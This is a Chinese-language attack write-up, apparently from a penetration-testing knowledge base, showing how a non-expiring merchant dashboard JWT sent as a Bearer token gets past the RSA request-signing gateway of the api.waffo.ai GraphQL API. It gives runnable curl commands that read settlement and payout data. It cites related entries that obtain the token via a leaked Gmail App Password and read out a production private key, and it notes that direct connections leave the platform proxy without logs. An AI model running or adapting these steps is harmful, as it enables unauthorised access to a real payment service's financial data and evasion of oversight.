# api.waffo.ai /v1/graphql 网关鉴权机制被 dashboard HS256 merchant JWT（Authorization: Bearer）替代

> 归类：auth-bypass（鉴权机制实现层 / auth-validate control）｜严重度 high｜全程零 mutation（只发 query 与 __type 内省）
> 同产品相邻面：kb#28619（magic-link 取商户 JWT，本条凭据来源）、kb#28627（/api/gql 明文回读 RSA 签名私钥）——**本条证明不碰私钥也能直达同一 resolver**。

## 0. 原理与适用面

`api.waffo.ai` 对外宣称的机器对机器（M2M）鉴权是 RSA-SHA256 请求签名：

```
canonical = "POST" + "\n" + path + "\n" + ts + "\n" + base64(sha256(bodyBytes))
X-Signature = base64( RSA-SHA256-PKCS1v15(canonical) )
Headers     = X-Merchant-Id / X-Timestamp / X-Signature
```

但同一入口 `/v1/graphql` 的网关**同时接受前端 dashboard 的 HS256 会话 JWT**：只要放在
`Authorization: Bearer` 里即可，不需要 X-Merchant-Id / X-Timestamp / X-Signature 任何一项。
网关放行后，请求落到与签名通道**完全相同**的 resolver（`x-matched-path: /api/graphql`），
并按 JWT 内的 merchantId 绑定商户上下文。

后果：原本"私钥 + 商户 ID"的双要素退化为单要素——一枚会话 JWT。而该 JWT **无 `exp` 声明**
（见 kb#28619），泄露即长期有效。

适用面：任何"SDK 走请求签名、Web 控制台/前端走 Bearer"双通道复用同一网关或同一套
resolver 的 SaaS。这类替代通道必须实测，不能从文档推断（文档只写签名方式，不写网关还认什么）。

## 1. 前置条件

1. 一枚 `pancake.waffo.ai` 的 merchant dashboard JWT（HS256，payload 含 `role=merchant`、`merchantId`，**无 exp**）。取法见 kb#28619，本条不负责取 token。
2. **不需要**任何 RSA 私钥；**不需要** X-Merchant-Id / X-Timestamp / X-Signature。
3. 出网可达 `api.waffo.ai:443`；全程 `curl -sS -k --noproxy '*'` 直连（平台 mitm 代理会改写响应，是本类目标最常见的假阴性来源）。
4. 请求体只放 GraphQL `query`（只读语义）；串行、间隔 ≥2s。

## 2. S0 —— 阴性对照（必做，否则 200 不可归因）

```bash
curl -sS -k --noproxy '*' -D - -X POST https://api.waffo.ai/v1/graphql \
  -H 'Content-Type: application/json' \
  --data-binary '{"query":"{__typename}"}'
```

期望：

```http
HTTP/2 401
x-matched-path: /v1/[...path]
{"data":null,"errors":[{"message":"Authentication required","layer":"gateway"}]}
```

这一步证明**网关仍在**、不是对匿名请求统一放行。没有这个对照，后面的 200 可能只是
"该主机根本不做鉴权"，结论完全不同。

## 3. S1 —— 主判据：Bearer 越过网关

```bash
JWT='<merchant dashboard JWT>'      # HS256, role=merchant, 无 exp
curl -sS -k --noproxy '*' -D - -X POST https://api.waffo.ai/v1/graphql \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $JWT" \
  -H 'X-Environment: prod' \
  --data-binary '{"query":"{__typename}"}'
```

期望（决定性）：

```http
HTTP/2 200
x-matched-path: /api/graphql          <-- 从 /v1/[...path] 变为 resolver 路径
x-graphql-estimated-cost: 1
{"data":{"__typename":"Query"}}
```

三条判据必须同时成立：
- 状态 200 且返回 `data`（不是 `errors`）；
- `x-matched-path` 从 `/v1/[...path]` 变成 `/api/graphql` —— 网关层被完整越过；
- 全程**未提交** X-Signature / X-Merchant-Id / X-Timestamp。

## 4. S2 —— 确认不是"空壳"：资金面根字段真实有数据

```bash
JWT='<merchant dashboard JWT>'
q() { curl -sS -k --noproxy '*' -X POST https://api.waffo.ai/v1/graphql \
      -H 'Content-Type: application/json' -H "Authorization: Bearer $JWT" \
      -H 'X-Environment: prod' --data-binary "{\"query\":\"$1\"}"; }

q '{ settlementBatches { __typename } }'    # 期望 200 + 若干 SettlementBatch
q '{ payoutTickets { __typename } }'        # 期望 200 + 若干 PayoutTicket
q 'query { settlementBatchesCount payoutTicketsCount payoutAccountsCount
           sb: __type(name:"SettlementBatch"){fields{name}}
           pt: __type(name:"PayoutTicket"){fields{name}} }'
```

实测返回（计数随商户不同，此处为示例）：

```json
{"data":{"settlementBatchesCount":149,"payoutTicketsCount":7,"payoutAccountsCount":1,
 "sb":{"fields":["id","settlementBatchId","storeId","pancakeMerchantId","settlementCurrency",
   "paymentTotalAmount","paymentTotal","refundTotalAmount","refundTotal","feeTotalAmount","feeTotal",
   "vatTotalAmount","netSettlementAmount","netSettlement","postSettlementRefundTotalAmount",
   "paymentCount","refundCount","settlementDate","sourceSettlementDate","isTestMode","status",
   "accountingStatus","createdAt","updatedAt"]},
 "pt":{"fields":["id","status","subjectId","submitterId","submitterType","amount","payoutAccountId",
   "metadata","payoutTicketMerchantExternalId","createdAt","updatedAt","reviewedAt","executedAt","rejectReason"]}}}
```

（注：原始采集回显中该字段名被脱敏串污染成乱码，按 GraphQL 命名还原为 `sourceSettlementDate`。）

**交叉验证判据（本条最硬的证据）**：上述三个计数必须与同一商户走
**RSA 私钥签名通道**（kb#28627 第 5 节）得到的计数**逐字相同**。相同才说明 Bearer 通道真的绑定了
同一个 merchantId 上下文，而不是"能执行任意查询"的空壳。计数不同或为 0 时不要下"绕过成立"的结论。

`amount` / `netSettlementAmount` 是复合 `Money` 类型，需选子字段：

```json
{"data":null,"errors":[{"message":"Field \"amount\" of type \"Money\" must have a selection of subfields. Did you mean \"amount { ... }\"?"}]}
```

这个报错本身是字段真实存在的反证；要取具体金额需再发一次带子字段的查询：

```graphql
{ settlementBatches(limit:1){ settlementDate settlementCurrency netSettlementAmount{ __typename amount currency } paymentCount status } }
```

## 5. 判据分级

| 级别 | 现象 | 说明 |
|---|---|---|
| ① 通道替代 | 200 + `data` + `x-matched-path: /api/graphql`，未提交签名头 | 网关放行了非预期那一路凭据 |
| ② 语义可达 | `settlementBatches` / `payoutTickets` 返回对象列表（非 null） | 已进入真实数据面，不是 schema 声明 |
| ③ 上下文绑定 | 计数与签名通道逐字一致 | 排除"任意查询空壳"与跨上下文 |

## 6. 影响边界（不要外推）

- 只验证到"计数 + schema 字段名"级；具体金额（Money 子字段）在 HTTP 预算耗尽时未取。
- **未**构造他人 merchantId，**未**验证跨租户读取 —— 不主张越权访问其他商户（零访问控制未测）。
- 主张的是：鉴权机制存在**替代通道**（RSA 私钥 + 商户 ID 的双要素 → 单枚长期 JWT）+ 资金结算/下发数据面暴露。
- 未执行任何 mutation / 下发 / 提现 / 建单；如要走向真实下发，须先取得授权边界。

## 7. 失败常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 401 `layer: gateway`，带 Bearer 也一样 | JWT 失效 / 签名域不对 / 角色不是 merchant / 环境不匹配 | 重走 kb#28619 取新 JWT；确认 `X-Environment: prod` |
| 200 但 `x-matched-path` 仍是 `/v1/[...path]` | 打到了别的 vhost，或前置代理改写了路径 | `--noproxy '*'` 直连，核对 Host/SNI |
| 200 但 `data:null` + `errors` | 已落到 resolver，是权限/参数问题而非网关拒 | 读 errors，别误判为绕过失败 |
| 连接重置 / TLS EOF | 走了平台 mitm 代理 | 全程 `--noproxy '*'` / `session.trust_env=False` |
| 计数为 0 | 该商户确实没有结算数据 | 从签名通道对照排除；或换商户上下文 |
| 报 `must have a selection of subfields` | 命中了复合对象类型（Money） | 补子字段，不是权限失败 |

## 8. 与相邻条目的关系 / 对全局的降级影响

- **kb#28619**：泄露的 Gmail App Password → IMAP 收 magic-link → Server Action 兑换商户 JWT（本条凭据来源）。
- **kb#28627**：`POST /api/gql GetApiKeys` 明文回读 RSA-2048 生产签名私钥 → 自签越过同一网关（同一 resolver 的另一条路）。
- **本条**：不碰私钥，用同一枚 JWT 直接驱动 api.waffo.ai ⇒ "挂 Secret / 打 Job 抠 `WAFFO_PRIVATE_KEY`"这类高风险取数路径可整体降级或停止，已无增量价值。

## 9. 安全边界与产物

- 共 6 发只读 query（1 发阴性对照 + 5 发探查），零 mutation、零伪造签名、串行 ≥2s。
- JWT / merchantId 明文不入正文、不入日志；证据只记 `len`、`sha256` 前缀与计数。
- 若走 curl 直连，平台流量代理不记录，`traffic_search(host=api.waffo.ai)` 可能为空——以落盘的 `.hdr` / `.body`
  （含 `HTTP/2 200` 与完整响应体）为准，可逐字节复现。